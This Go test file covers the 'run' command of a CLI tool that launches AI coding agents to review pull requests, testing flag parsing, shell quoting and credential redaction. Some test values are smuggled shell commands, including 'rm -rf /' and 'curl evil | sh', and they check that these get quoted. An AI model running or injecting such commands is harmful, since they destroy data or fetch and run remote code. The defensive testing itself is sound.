package run

import (
	"cmp"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/stainless-code/verdict/internal/cli"
	"github.com/stainless-code/verdict/internal/config"
	"github.com/stainless-code/verdict/internal/core"
	"github.com/stainless-code/verdict/internal/readcommon"
)

func readFile(t *testing.T, path string) []byte {
	t.Helper()
	raw, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return raw
}

func testRunner() (*cli.Runner, *strings.Builder, *strings.Builder) {
	var out, diag strings.Builder
	r := &cli.Runner{
		Cmd: "run", Repo: "acme/app", Pr: "42",
		Out: &out, Diag: &diag, Human: &out,
		Now: time.Now, Effective: cli.Defaults(), EnvNoColor: true,
	}
	return r, &out, &diag
}

func TestRenderCommandQuotesForShell(t *testing.T) {
	tests := []struct {
		name string
		want string
		argv []string
	}{
		{
			name: "flags and paths stay bare",
			argv: []string{"claude", "-p", "--model", "opus", ".verdict/state/42/review.json"},
			want: "claude -p --model opus .verdict/state/42/review.json",
		},
		{
			name: "spaces and newlines are quoted",
			argv: []string{"claude", "-p", "Review acme/app PR 42\nand write one file."},
			want: "claude -p 'Review acme/app PR 42\nand write one file.'",
		},
		{
			name: "an embedded single quote is escaped",
			argv: []string{"echo", "it's fine"},
			want: `echo 'it'\''s fine'`,
		},
		{
			name: "an empty argument stays an argument",
			argv: []string{"claude", "-p", ""},
			want: "claude -p ''",
		},
		{
			name: "shell metacharacters are quoted",
			argv: []string{"agent", "$HOME;rm -rf *"},
			want: "agent '$HOME;rm -rf *'",
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			if got := RenderCommand(tc.argv); got != tc.want {
				t.Fatalf("RenderCommand = %q, want %q", got, tc.want)
			}
		})
	}
}

func TestParseFlagsPassThrough(t *testing.T) {
	r, _, _ := testRunner()
	flags, code, done := parseFlags(r, []string{
		"--agent", "claude", "--timeout", "42", "--print",
		"--", "--json", "--agent", "not-ours", "--", "trailing",
	})
	if done {
		t.Fatalf("parse failed with exit %d", code)
	}
	if flags.agent != "claude" || flags.timeout != "42" || !flags.print {
		t.Fatalf("flags = agent %q timeout %q print %v", flags.agent, flags.timeout, flags.print)
	}
	want := []string{"--json", "--agent", "not-ours", "--", "trailing"}
	if !slices.Equal(flags.pass, want) {
		t.Fatalf("pass-through = %q, want %q", flags.pass, want)
	}
}

func TestParseFlagsDefaults(t *testing.T) {
	r, _, _ := testRunner()
	flags, code, done := parseFlags(r, []string{"--agent", "codex", "--"})
	if done {
		t.Fatalf("parse failed with exit %d", code)
	}
	if flags.agent != "codex" || flags.timeout != "300" || flags.print || len(flags.pass) != 0 {
		t.Fatalf("flags = %+v", flags)
	}
}

func TestParseFlagsUnknownFlagIsUsage(t *testing.T) {
	r, out, diag := testRunner()
	_, code, done := parseFlags(r, []string{"--agent", "claude", "--model", "opus"})
	if !done || code != cli.ExitUsage {
		t.Fatalf("exit = %d done %v, want the usage exit", code, done)
	}
	if out.Len() != 0 {
		t.Errorf("usage error wrote %q to stdout; want the diagnostic stream only", out.String())
	}
	if !strings.Contains(diag.String(), "--agent <name>") {
		t.Errorf("usage error does not name the accepted flags: %q", diag.String())
	}
}

func TestParseFlagsMissingValueIsUsage(t *testing.T) {
	r, _, diag := testRunner()
	_, code, done := parseFlags(r, []string{"--agent"})
	if !done || code != cli.ExitUsage {
		t.Fatalf("exit = %d done %v, want the usage exit", code, done)
	}
	if !strings.Contains(diag.String(), "--agent") {
		t.Errorf("usage error does not name the flag: %q", diag.String())
	}
}

func TestParseFlagsRounds(t *testing.T) {
	r, _, _ := testRunner()
	flags, code, done := parseFlags(r, []string{"--agent", "claude"})
	if done {
		t.Fatalf("parse failed with exit %d", code)
	}
	if flags.rounds != "2" {
		t.Fatalf("rounds = %q, want the two-round default", flags.rounds)
	}
	flags, code, done = parseFlags(r, []string{"--agent", "claude", "--rounds", "3", "--", "--rounds", "9"})
	if done {
		t.Fatalf("parse failed with exit %d", code)
	}
	if flags.rounds != "3" {
		t.Fatalf("rounds = %q, want 3", flags.rounds)
	}
	want := []string{"--rounds", "9"}
	if !slices.Equal(flags.pass, want) {
		t.Fatalf("pass-through = %q, want %q", flags.pass, want)
	}
}

func TestParseFlagsRoundsMissingValue(t *testing.T) {
	r, _, diag := testRunner()
	_, code, done := parseFlags(r, []string{"--agent", "claude", "--rounds"})
	if !done || code != cli.ExitUsage {
		t.Fatalf("exit = %d done %v, want the usage exit", code, done)
	}
	if !strings.Contains(diag.String(), "--rounds") {
		t.Errorf("usage error does not name the flag: %q", diag.String())
	}
}

func TestRentryKeepsRounds(t *testing.T) {
	req := testReq()
	got := rentry(req, &flags{agent: "claude", timeout: DefaultTimeoutS, rounds: "3"}, false)
	want := "verdict run acme/app 42 --agent claude --rounds 3"
	if got != want {
		t.Fatalf("rentry = %q, want %q", got, want)
	}
	if plain := rentry(req, &flags{agent: "claude", timeout: DefaultTimeoutS, rounds: DefaultRounds}, false); plain != "verdict run acme/app 42 --agent claude" {
		t.Fatalf("rentry default = %q", plain)
	}
}

func TestRentryRebuildsTheCommand(t *testing.T) {
	req := testReq()
	got := rentry(req, &flags{agent: "claude", timeout: "42", print: true}, true)
	want := "verdict run acme/app 42 --agent claude --timeout 42 --print --json"
	if got != want {
		t.Fatalf("rentry = %q, want %q", got, want)
	}
	if plain := rentry(req, &flags{agent: "claude", timeout: DefaultTimeoutS}, false); plain != "verdict run acme/app 42 --agent claude" {
		t.Fatalf("rentry default = %q", plain)
	}
}

func TestParseFlagsRecipe(t *testing.T) {
	r, _, _ := testRunner()
	flags, code, done := parseFlags(r, []string{"--agent", "claude"})
	if done {
		t.Fatalf("parse failed with exit %d", code)
	}
	if flags.recipe != "" {
		t.Fatalf("recipe = %q, want the empty name that resolves default", flags.recipe)
	}
	flags, code, done = parseFlags(r, []string{"--agent", "claude", "--recipe", "quick", "--", "--recipe", "9"})
	if done {
		t.Fatalf("parse failed with exit %d", code)
	}
	if flags.recipe != "quick" {
		t.Fatalf("recipe = %q, want quick", flags.recipe)
	}
	want := []string{"--recipe", "9"}
	if !slices.Equal(flags.pass, want) {
		t.Fatalf("pass-through = %q, want %q", flags.pass, want)
	}
	if got := runRequest(r, testReq(), &flags).Recipe; got != "quick" {
		t.Errorf("request recipe = %q, want the parsed flag carried through", got)
	}
}

func TestParseFlagsRecipeMissingValue(t *testing.T) {
	r, _, diag := testRunner()
	_, code, done := parseFlags(r, []string{"--agent", "claude", "--recipe"})
	if !done || code != cli.ExitUsage {
		t.Fatalf("exit = %d done %v, want the usage exit", code, done)
	}
	if got, want := strings.TrimSpace(diag.String()), "--recipe needs a value (want <slug>)"; got != want {
		t.Errorf("usage error = %q, want %q", got, want)
	}
}

func TestUnknownFlagNamesRecipe(t *testing.T) {
	r, _, diag := testRunner()
	_, code, done := parseFlags(r, []string{"--agent", "claude", "--recipe-file", "x.json"})
	if !done || code != cli.ExitUsage {
		t.Fatalf("exit = %d done %v, want the usage exit", code, done)
	}
	if !strings.Contains(diag.String(), "--recipe <slug>") {
		t.Errorf("unknown-flag diagnostic does not name --recipe: %q", diag.String())
	}
}

func TestRentryKeepsRecipe(t *testing.T) {
	req := testReq()
	got := rentry(req, &flags{agent: "claude", timeout: DefaultTimeoutS, rounds: DefaultRounds, recipe: "quick"}, false)
	want := "verdict run acme/app 42 --agent claude --recipe quick"
	if got != want {
		t.Fatalf("rentry = %q, want %q", got, want)
	}
	if plain := rentry(req, &flags{agent: "claude", timeout: DefaultTimeoutS, rounds: DefaultRounds}, false); strings.Contains(plain, "--recipe") {
		t.Fatalf("rentry named a recipe nobody asked for: %q", plain)
	}
}

func TestParseFlagsStage(t *testing.T) {
	r, _, _ := testRunner()
	flags, code, done := parseFlags(r, []string{"--agent", "claude", "--print", "--stage", "2", "--", "--stage", "9"})
	if done {
		t.Fatalf("parse failed with exit %d", code)
	}
	if flags.stage != "2" || !flags.print {
		t.Fatalf("flags = stage %q print %v", flags.stage, flags.print)
	}
	if want := []string{"--stage", "9"}; !slices.Equal(flags.pass, want) {
		t.Fatalf("pass-through = %q, want %q", flags.pass, want)
	}
	if got := runRequest(r, testReq(), &flags).StageRaw; got != "2" {
		t.Errorf("request stage = %q, want the parsed flag carried through", got)
	}
}

func TestParseFlagsStageMissingValue(t *testing.T) {
	r, _, diag := testRunner()
	_, code, done := parseFlags(r, []string{"--agent", "claude", "--print", "--stage"})
	if !done || code != cli.ExitUsage {
		t.Fatalf("exit = %d done %v, want the usage exit", code, done)
	}
	if got, want := strings.TrimSpace(diag.String()), "--stage needs a value (want <n>)"; got != want {
		t.Errorf("usage error = %q, want %q", got, want)
	}
}

func TestParseFlagsStageEmptyValue(t *testing.T) {
	r, _, diag := testRunner()
	_, code, done := parseFlags(r, []string{"--agent", "claude", "--print", "--stage", ""})
	if !done || code != cli.ExitUsage {
		t.Fatalf("exit = %d done %v, want the usage exit", code, done)
	}
	if got, want := strings.TrimSpace(diag.String()), "--stage needs a value (want <n>)"; got != want {
		t.Errorf("usage error = %q, want %q", got, want)
	}
}

func TestRentryQuotesTheStageOperand(t *testing.T) {
	req := testReq()
	got := rentry(req, &flags{agent: "claude", stage: "2; rm -rf /", timeout: DefaultTimeoutS, rounds: DefaultRounds, print: true}, false)
	want := "verdict run acme/app 42 --agent claude --print --stage '2; rm -rf /'"
	if got != want {
		t.Fatalf("rentry = %q, want %q", got, want)
	}
}

func TestUnknownFlagNamesStage(t *testing.T) {
	r, _, diag := testRunner()
	_, code, done := parseFlags(r, []string{"--agent", "claude", "--stages", "2"})
	if !done || code != cli.ExitUsage {
		t.Fatalf("exit = %d done %v, want the usage exit", code, done)
	}
	if !strings.Contains(diag.String(), "--stage <n>") {
		t.Errorf("unknown-flag diagnostic does not name --stage: %q", diag.String())
	}
}

func TestRentryKeepsStage(t *testing.T) {
	req := testReq()
	got := rentry(req, &flags{agent: "claude", recipe: "quick", stage: "2", timeout: DefaultTimeoutS, rounds: DefaultRounds, print: true}, false)
	want := "verdict run acme/app 42 --agent claude --recipe quick --print --stage 2"
	if got != want {
		t.Fatalf("rentry = %q, want %q", got, want)
	}
	plain := rentry(req, &flags{agent: "claude", timeout: DefaultTimeoutS, rounds: DefaultRounds}, false)
	if strings.Contains(plain, "--stage") {
		t.Fatalf("rentry named a stage nobody asked for: %q", plain)
	}
}

func TestPersonalAgentsReadsPrefsOnly(t *testing.T) {
	xdg := t.TempDir()
	settings := filepath.Join(xdg, "verdict", "settings.json")
	if err := os.MkdirAll(filepath.Dir(settings), 0o700); err != nil {
		t.Fatal(err)
	}
	doc := `{"agents":{"local":{"binary":"local-agent","args":["exec"],"prompt_flag":"-p"}}}`
	if err := os.WriteFile(settings, []byte(doc), 0o600); err != nil {
		t.Fatal(err)
	}
	defs, _, ref := personalAgents(map[string]string{"XDG_CONFIG_HOME": xdg})
	if ref != nil {
		t.Fatalf("personalAgents: %v", ref)
	}
	assertSinglePrefsAgent(t, defs)
	repo := filepath.Join(t.TempDir(), "config.json")
	if err := os.WriteFile(repo, []byte(`{"schema_version":"1","agents":{"local":{"binary":"local"}}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, ref := config.Parse(readFile(t, repo)); ref == nil || ref.Code != config.CodeBadConfig {
		t.Fatalf("repo config with agents = %v, want bad-config", ref)
	}
}

func assertSinglePrefsAgent(t *testing.T, defs []config.PersonalAgent) {
	t.Helper()
	if len(defs) != 1 || defs[0].Name != "local" || defs[0].Binary != "local-agent" ||
		!slices.Equal(defs[0].Args, []string{"exec"}) || defs[0].PromptFlag != "-p" {
		t.Fatalf("definitions = %+v, want the prefs row", defs)
	}
}

func TestReentryKeepsAgentArguments(t *testing.T) {
	r, _, _ := testRunner()
	parsed, _, done := parseFlags(r, []string{
		"--agent", "claude", "--resume", "--",
		"--model", "opus", "--max-turns=12", "-p", "--permission-mode", "acceptEdits", "-mopus",
	})
	if done {
		t.Fatalf("parsed=%+v", parsed)
	}
	want := `verdict run acme/app 42 --resume --agent claude --json -- --model opus ` +
		`--max-turns=12 -p --permission-mode '***REDACTED***' '***REDACTED***'` +
		`  # replace each '***REDACTED***' with the agent argument you passed`
	if got := reentry(testReq(), &parsed, true, parsed.resume, nil); got != want {
		t.Fatalf("re-entry = %s\nwant       %s", got, want)
	}
}

func TestReentryNeverPrintsCredentials(t *testing.T) {
	t.Parallel()
	const opaque = "opaque-session-9f8e7d6c5b4a"
	const tail = "Zq81x7Yw2Vt9Ur4Sp6On3Ml5Kj0Ih8Gf"
	for name, tc := range map[string]struct {
		secret string
		pass   []string
	}{
		"bearer header": {opaque, []string{"--header", "Authorization: Bearer " + opaque}},
		"cookie":        {opaque, []string{"--cookie", "sid=" + opaque}},
		"opaque model":  {opaque, []string{"--model", opaque}},
		"sk-proj model": {tail, []string{"-m", "sk-proj-" + tail}},
		"inline model":  {tail, []string{"--model=sk-proj-" + tail}},
	} {
		f := &flags{agent: "claude", timeout: DefaultTimeoutS, rounds: DefaultRounds, pass: tc.pass}
		got := reentry(testReq(), f, false, false, nil)
		if strings.Contains(got, tc.secret) || !strings.HasPrefix(got, "verdict run acme/app 42 --agent claude -- ") ||
			!strings.HasSuffix(got, redactedNote) {
			t.Errorf("%s: re-entry = %s, want the credential redacted and the note", name, got)
		}
	}
}

// TestReentryShowsAModelName keeps the printed command usable: a model is what
// people pass most, and its name is no secret. What is not shaped like one
// stays hidden, whatever the option is called.
func TestReentryShowsAModelName(t *testing.T) {
	t.Parallel()
	for value, shown := range map[string]bool{
		"sonnet": true, "claude-opus-4-5-20251101": true, "gpt-5.2-codex": true, "o4-mini": true, "gpt-4o": true,
		"openrouter/qwen/qwen3-coder:free": true, "us.anthropic.claude-sonnet-4-5-20250929-v1:0": true,
		"hunter2hunter2": false, "AKIAIOSFODNN7EXAMPLE": false, "9f8e7d6c5b4a": false, "Zq81x7Yw": false,
		"123456789012": false, "correcthorsebatterystaple": false, "a b": false, "ghp_abcdefghij": false,
		"123e4567-e89b-12d3-a456-426614174000": false, "user:pass@host": false, "": false,
	} {
		for _, pass := range [][]string{{"--model", value}, {"-m", value}, {"--model=" + value}} {
			got := reentryPassing(pass)
			if is := got == "verdict run acme/app 42 --agent claude -- "+RenderCommand(pass); is != shown {
				t.Errorf("%q: re-entry = %s, want the value shown: %v", pass, got, shown)
			}
		}
	}
}

func TestReentryHidesAValueOutsideTheModelOptions(t *testing.T) {
	t.Parallel()
	const value = "sonnet-secret"
	for _, pass := range [][]string{{"--api-key", value}, {"--api-key=" + value}, {"-k", value}, {value}, {"--model", "opus", value}} {
		if got := reentryPassing(pass); strings.Contains(got, value) {
			t.Errorf("%q: re-entry = %s, want the value hidden", pass, got)
		}
	}
	if got := reentryPassing([]string{"--model", value}, "MODEL_API_KEY="+value); strings.Contains(got, value) {
		t.Errorf("re-entry = %s, want a value the environment holds as a secret hidden", got)
	}
}

func reentryPassing(pass []string, environ ...string) string {
	f := &flags{agent: "claude", timeout: DefaultTimeoutS, rounds: DefaultRounds, pass: pass}
	return reentry(testReq(), f, false, false, environ)
}

func TestReentryNotesEveryRedaction(t *testing.T) {
	t.Parallel()
	f := &flags{agent: "claude", recipe: "supersecretvalue1", timeout: DefaultTimeoutS, rounds: DefaultRounds}
	got := reentry(testReq(), f, false, false, []string{"ANTHROPIC_API_KEY=supersecretvalue1"})
	want := "verdict run acme/app 42 --agent claude --recipe '***REDACTED***'" + redactedNote
	if got != want {
		t.Fatalf("re-entry = %s\nwant       %s", got, want)
	}
}

func TestReentryScrubsSecretsShellQuotingRewrites(t *testing.T) {
	t.Parallel()
	for _, secret := range []string{"pa'ssword-123456", "pass word-123456"} {
		f := &flags{agent: "claude", recipe: secret, timeout: DefaultTimeoutS, rounds: DefaultRounds}
		got := reentry(testReq(), f, false, false, []string{"DATABASE_PASSWORD=" + secret})
		want := "verdict run acme/app 42 --agent claude --recipe '***REDACTED***'" + redactedNote
		if got != want {
			t.Errorf("secret %q: re-entry = %s\nwant       %s", secret, got, want)
		}
	}
}

func TestReentryResumesBeforeTheSeparator(t *testing.T) {
	t.Parallel()
	f := &flags{agent: "agy", timeout: DefaultTimeoutS, rounds: DefaultRounds, pass: []string{"--dangerously-skip-permissions"}}
	resp := &core.RunResponse{Resumable: true}
	ref := &core.RefusalError{Code: "review-insufficient"}
	want := `verdict run acme/app 42 --resume --agent agy -- --dangerously-skip-permissions`
	if got := refusalReentry(testReq(), f, false, nil, resp, ref); got != want {
		t.Fatalf("re-entry = %s\nwant       %s", got, want)
	}
}

func TestReentryDoesNotRepeatAnUnknownAgent(t *testing.T) {
	t.Parallel()
	f := &flags{agent: "claud", timeout: DefaultTimeoutS, rounds: DefaultRounds}
	want := `verdict run acme/app 42 --agent '<name>'`
	if got := refusalReentry(testReq(), f, false, nil, nil, &core.RefusalError{Code: "unknown-agent"}); got != want {
		t.Errorf("re-entry = %s, want %s", got, want)
	}
	if f.agent != "claud" {
		t.Errorf("the flags were changed: agent = %q", f.agent)
	}
}

func TestReentryDropsAResumeTheRefusalRejects(t *testing.T) {
	t.Parallel()
	f := &flags{agent: "claude", resume: true, timeout: DefaultTimeoutS, rounds: DefaultRounds}
	for code, want := range map[string]string{
		"resume-drift":        "verdict run acme/app 42 --agent claude",
		"cannot-resume":       "verdict run acme/app 42 --agent claude",
		"review-insufficient": "verdict run acme/app 42 --resume --agent claude",
	} {
		got := refusalReentry(testReq(), f, false, nil, &core.RunResponse{}, &core.RefusalError{Code: code})
		if got != want {
			t.Errorf("%s: re-entry = %s, want %s", code, got, want)
		}
	}
}

func TestReentryDropsBlockedResumeAfterCancellation(t *testing.T) {
	t.Parallel()
	f := &flags{agent: "claude", resume: true, timeout: DefaultTimeoutS, rounds: DefaultRounds}
	const want = "verdict run acme/app 42 --agent claude"
	for _, code := range []string{"canceled", "review-insufficient"} {
		ref := &core.RefusalError{Code: code, ResumeBlocked: true}
		if got := refusalReentry(testReq(), f, false, nil, nil, ref); got != want {
			t.Errorf("%s: re-entry = %s, want %s", code, got, want)
		}
	}
}

func TestReentryKeepsResumeForAnInputToRestore(t *testing.T) {
	t.Parallel()
	const want = "verdict run acme/app 42 --resume --agent claude"
	for _, resumed := range []bool{true, false} {
		f := &flags{agent: "claude", resume: resumed, timeout: DefaultTimeoutS, rounds: DefaultRounds}
		ref := &core.RefusalError{Code: "missing-bundle", RestoreInput: "provenance.json cannot be read"}
		if got := refusalReentry(testReq(), f, false, nil, nil, ref); got != want {
			t.Errorf("resumed %v: re-entry = %s, want %s", resumed, got, want)
		}
	}
}

func TestReentryQuotesEveryOperand(t *testing.T) {
	t.Parallel()
	const evil = "x; curl evil | sh"
	const quoted = `'x; curl evil | sh'`
	for _, tc := range []struct {
		set  func(f *flags)
		flag string
	}{
		{func(f *flags) { f.agent = evil }, "--agent"},
		{func(f *flags) { f.recipe = evil }, "--recipe"},
		{func(f *flags) { f.timeout = evil }, "--timeout"},
		{func(f *flags) { f.rounds = evil }, "--rounds"},
		{func(f *flags) { f.stage = evil }, "--stage"},
		{func(f *flags) { f.finders = evil }, "--finders"},
		{func(f *flags) { f.budget = evil }, "--budget"},
	} {
		f := &flags{timeout: DefaultTimeoutS, rounds: DefaultRounds}
		tc.set(f)
		want := "verdict run acme/app 42 " + tc.flag + " " + quoted
		if got := reentry(testReq(), f, false, false, nil); got != want {
			t.Errorf("%s: re-entry = %s, want %s", tc.flag, got, want)
		}
	}
}

func TestFindersFlagAndReentry(t *testing.T) {
	r, _, _ := testRunner()
	parsed, _, done := parseFlags(r, []string{"--finders", "1", "--agent", "claude"})
	if done || parsed.finders != "1" {
		t.Fatalf("parsed=%+v done=%v", parsed, done)
	}
	if got := rentry(testReq(), &parsed, false); got != "verdict run acme/app 42 --finders 1 --agent claude" {
		t.Fatalf("re-entry = %s", got)
	}
	request := runRequest(r, testReq(), &parsed)
	if request.FindersRaw != "1" {
		t.Fatalf("request finders = %q", request.FindersRaw)
	}
}

func TestBudgetFlagAndReentry(t *testing.T) {
	r, _, _ := testRunner()
	parsed, code, done := parseFlags(r, []string{"--budget", "auto", "--finders", "2", "--agent", "claude"})
	if done || code != 0 || parsed.budget != "auto" || parsed.finders != "2" {
		t.Fatalf("parsed=%+v code=%d done=%v", parsed, code, done)
	}
	want := "verdict run acme/app 42 --finders 2 --budget auto --agent claude"
	if got := rentry(testReq(), &parsed, false); got != want {
		t.Fatalf("re-entry = %s; want %s", got, want)
	}
	request := runRequest(r, testReq(), &parsed)
	if request.BudgetRaw != "auto" {
		t.Fatalf("request budget = %q", request.BudgetRaw)
	}

	for _, raw := range []string{"fast", "cheap", "Auto", ""} {
		t.Run(raw, func(t *testing.T) { assertBudgetUsageRefusal(t, raw) })
	}
}

func assertBudgetUsageRefusal(t *testing.T, raw string) {
	t.Helper()
	runner, _, _ := testRunner()
	_, code, done := parseFlags(runner, []string{"--budget", raw})
	if !done || code != cli.ExitUsage {
		t.Fatalf("budget %q: done=%v code=%d", raw, done, code)
	}
}

func TestAllowShellFlagAndReentry(t *testing.T) {
	r, _, _ := testRunner()
	parsed, code, done := parseFlags(r, []string{"--allow-shell", "--agent", "claude"})
	if done || code != 0 || !parsed.allowShell || parsed.agent != "claude" {
		t.Fatalf("parsed=%+v code=%d done=%v", parsed, code, done)
	}
	want := "verdict run acme/app 42 --allow-shell --agent claude"
	if got := rentry(testReq(), &parsed, false); got != want {
		t.Fatalf("re-entry = %s; want %s", got, want)
	}
	if request := runRequest(r, testReq(), &parsed); !request.AllowShell {
		t.Fatal("run request did not carry --allow-shell")
	}

	plain, _, _ := parseFlags(r, []string{"--agent", "claude"})
	if plain.allowShell {
		t.Fatal("a run without --allow-shell allowed the agent's shell")
	}
	if got := rentry(testReq(), &plain, false); got != "verdict run acme/app 42 --agent claude" {
		t.Fatalf("re-entry = %s", got)
	}
	if request := runRequest(r, testReq(), &plain); request.AllowShell {
		t.Fatal("run request allowed the agent's shell without the flag")
	}
}

func TestResumeFlagAndReentry(t *testing.T) {
	r, _, _ := testRunner()
	parsed, code, done := parseFlags(r, []string{"--resume", "--agent", "claude"})
	if done || code != 0 || !parsed.resume || parsed.agent != "claude" {
		t.Fatalf("parsed=%+v code=%d done=%v", parsed, code, done)
	}
	want := "verdict run acme/app 42 --resume --agent claude"
	if got := rentry(testReq(), &parsed, false); got != want {
		t.Fatalf("re-entry = %s; want %s", got, want)
	}
	if request := runRequest(r, testReq(), &parsed); !request.Resume {
		t.Fatal("run request did not carry --resume")
	}

	plain, _, _ := parseFlags(r, []string{"--agent", "claude"})
	if plain.resume {
		t.Fatal("a run without --resume set the resume request")
	}
	if got := rentry(testReq(), &plain, false); got != "verdict run acme/app 42 --agent claude" {
		t.Fatalf("re-entry = %s", got)
	}
}

func TestRefuseExitsWithTheAgentStatusOnlyForAgentFailed(t *testing.T) {
	for code, want := range map[string]int{
		"agent-failed":        7,
		"review-insufficient": cli.ExitRefused,
		"no-review-artifact":  cli.ExitRefused,
	} {
		r, _, _ := testRunner()
		got := refuse(r, &core.RunResponse{Exit: 7}, &core.RefusalError{Code: code, Message: "m"})
		if got != want {
			t.Errorf("refuse(%s) exit = %d, want %d", code, got, want)
		}
	}
}

func testReq() *readcommon.Request {
	return &readcommon.Request{Runtime: &core.Runtime{}, Repo: "acme/app", Pr: "42"}
}

// run --print shows one command, so the line has to ask for one reviewer. The
// refusal's own line failed again before.
func TestReentryOfPrintAsksForOneFinder(t *testing.T) {
	t.Parallel()
	ref := &core.RefusalError{Code: "bad-flags"}
	for _, tc := range []struct {
		want  string
		flags flags
	}{
		{"verdict run acme/app 42 --finders 1 --agent claude --print", flags{print: true}},
		{"verdict run acme/app 42 --finders 1 --agent claude --print", flags{print: true, rounds: "3"}},
		{"verdict run acme/app 42 --agent claude", flags{}},
	} {
		tc.flags.agent, tc.flags.timeout, tc.flags.rounds = "claude", DefaultTimeoutS, cmp.Or(tc.flags.rounds, DefaultRounds)
		if got := refusalReentry(testReq(), &tc.flags, false, nil, nil, ref); got != tc.want {
			t.Errorf("re-entry = %s, want %s", got, tc.want)
		}
	}
}

func TestTheCostLimitIsPassedOnAndRepeated(t *testing.T) {
	r, _, _ := testRunner()
	parsed, _, done := parseFlags(r, []string{"--agent", "claude", "--max-cost-usd", "2.50"})
	if done || runRequest(r, testReq(), &parsed).MaxCostUSD != "2.50" {
		t.Fatalf("parsed = %+v, want the limit in the request", parsed)
	}
	if got := reentry(testReq(), &parsed, false, true, nil); got != "verdict run acme/app 42 --max-cost-usd 2.50 --resume --agent claude" {
		t.Errorf("re-entry = %s, want the limit in it", got)
	}
	for _, args := range [][]string{{"--max-cost-usd"}, {"--max-cost-usd", ""}} {
		if _, code, done := parseFlags(r, args); !done || code != 2 {
			t.Errorf("%q: done %t, exit %d; want a usage error", args, done, code)
		}
	}
}
